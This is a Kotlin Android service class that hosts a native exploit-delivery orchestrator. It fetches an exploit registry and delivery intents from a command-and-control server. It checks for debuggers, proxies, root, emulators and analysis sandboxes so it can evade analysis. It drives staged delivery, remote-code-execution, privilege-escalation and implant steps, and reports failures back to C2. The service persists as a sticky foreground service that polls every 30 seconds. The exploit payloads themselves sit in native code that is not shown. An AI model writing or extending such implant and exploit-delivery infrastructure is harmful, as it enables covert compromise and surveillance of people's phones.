package com.myapp.agent.delivery

import android.app.Notification
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Hosts the delivery orchestrator (Rust) on the agent.
 *
 * Responsibilities:
 *   - Fetch the exploit registry from the server on start.
 *   - Fetch pending delivery intents for this endpoint.
 *   - Run env detection before each intent; if not clean, fire the kill switch
 *     and report the reason.
 *   - Drive the orchestrator; every stage event goes to the local audit chain
 *     and every failure goes to C2 feedback.
 *
 * The Rust side owns the actual delivery loop and the ABI contract. This
 * Kotlin class is the Android-side host: it gives Rust a lifecycle, a network,
 * and a place to write audit + C2 records.
 */
class DeliveryService : Service() {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private lateinit var probes: EnvDetectProbes
    private lateinit var transport: DeliveryTransport
    private lateinit var audit: DeliveryAudit
    private val kill = AtomicBoolean(false)

    external fun nativeCreateOrchestrator(registryJson: String): Long
    external fun nativeRunIntent(
        handle: Long,
        intentJson: String,
    ): String // returns JSON ExploitReport
    external fun nativeCancel(handle: Long)
    external fun nativeDestroy(handle: Long)

    private var orchestratorHandle: Long = 0L

    override fun onCreate() {
        super.onCreate()
        probes = EnvDetectProbes(this)
        transport = DeliveryTransport(this)
        audit = DeliveryAudit(this)
        startForeground(NOTIF_ID, buildNotification())
        scope.launch { bootLoop() }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        kill.set(true)
        if (orchestratorHandle != 0L) {
            runCatching { nativeCancel(orchestratorHandle) }
            runCatching { nativeDestroy(orchestratorHandle) }
            orchestratorHandle = 0L
        }
        scope.cancel()
        super.onDestroy()
    }

    private suspend fun bootLoop() {
        while (scope.isActive && !kill.get()) {
            runCatching { tick() }.onFailure { Log.w(TAG, "tick failed", it) }
            delay(POLL_INTERVAL_MS)
        }
    }

    private suspend fun tick() {
        // 1. Environment gate.
        val env = detectEnvironment()
        if (!env.isClean()) {
            Log.w(TAG, "environment not clean: ${env.signals}")
            audit.recordKill(env.signals)
            transport.postC2(
                taxonomy = "environment_" + env.primarySignal(),
                stage = "pre_delivery",
                code = 0,
                reason = env.signals.joinToString(","),
            )
            kill.set(true)
            return
        }

        // 2. Registry (idempotent; cheap). Rewrite so_path to absolute
        // on-device paths (packaged mock via nativeLibraryDir or staged files).
        if (orchestratorHandle == 0L) {
            ExploitSoResolver.ensureStagedFromAssets(this)
            val registry = ExploitSoResolver.rewriteRegistry(this, transport.fetchRegistry())
            orchestratorHandle = nativeCreateOrchestrator(registry.toString())
            if (orchestratorHandle == 0L) {
                Log.e(TAG, "failed to create orchestrator")
                return
            }
        }

        // 3. Pending intents.
        val intents = transport.fetchPendingIntents()
        for (i in intents) {
            if (kill.get()) return
            audit.recordIntentDispatched(i)
            val enriched = ExploitSoResolver.enrichIntent(this, i)
            val report = runCatching {
                nativeRunIntent(orchestratorHandle, enriched.toString())
            }.getOrElse { e ->
                Log.e(TAG, "nativeRunIntent failed", e)
                return@getOrElse """{"status":8,"reached_stage":0,"failure_code":0,"failure_reason":"host_error"}"""
            }
            val parsed = JSONObject(report)
            audit.recordIntentCompleted(i.getString("intent_id"), parsed)
            if (parsed.optInt("status", 8) != 0) {
                transport.postC2(
                    taxonomy = taxonomyFor(parsed.optInt("status", 8)),
                    stage = stageFor(parsed.optInt("reached_stage", 0)),
                    code = parsed.optInt("failure_code", 0),
                    reason = parsed.optString("failure_reason", ""),
                )
            } else {
                transport.reportIntentSucceeded(i.getString("intent_id"))
            }
        }
    }

    private fun detectEnvironment(): EnvReport {
        val signals = mutableListOf<String>()
        if (probes.debuggerAttached()) signals += "debugger"
        if (probes.proxyConfigured()) signals += "proxy"
        if (probes.rooted()) signals += "rooted"
        if (probes.emulator()) signals += "emulator"
        if (probes.analysisSandbox()) signals += "sandbox"
        return EnvReport(signals)
    }

    private fun taxonomyFor(status: Int): String = when (status) {
        1 -> "no_chain_for_fingerprint"
        2 -> "target_mismatch"
        3 -> "delivery_stage_failed"
        4 -> "rce_stage_failed"
        5 -> "lpe_stage_failed"
        6 -> "implant_stage_failed"
        7 -> "cancelled"
        else -> "internal"
    }

    private fun stageFor(stage: Int): String = when (stage) {
        0 -> "delivery"
        1 -> "rce"
        2 -> "lpe"
        3 -> "implant"
        else -> "delivery"
    }

    private fun buildNotification(): Notification =
        NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("myapp delivery")
            .setContentText("Active")
            .setSmallIcon(android.R.drawable.stat_sys_upload)
            .setOngoing(true)
            .build()

    data class EnvReport(val signals: List<String>) {
        fun isClean(): Boolean = signals.isEmpty()
        fun primarySignal(): String = signals.firstOrNull() ?: "clean"
    }

    companion object {
        const val CHANNEL_ID = "delivery"
        const val NOTIF_ID = 2
        private const val TAG = "DeliveryService"
        private const val POLL_INTERVAL_MS = 30_000L

        init {
            System.loadLibrary("agent_delivery")
        }
    }
}
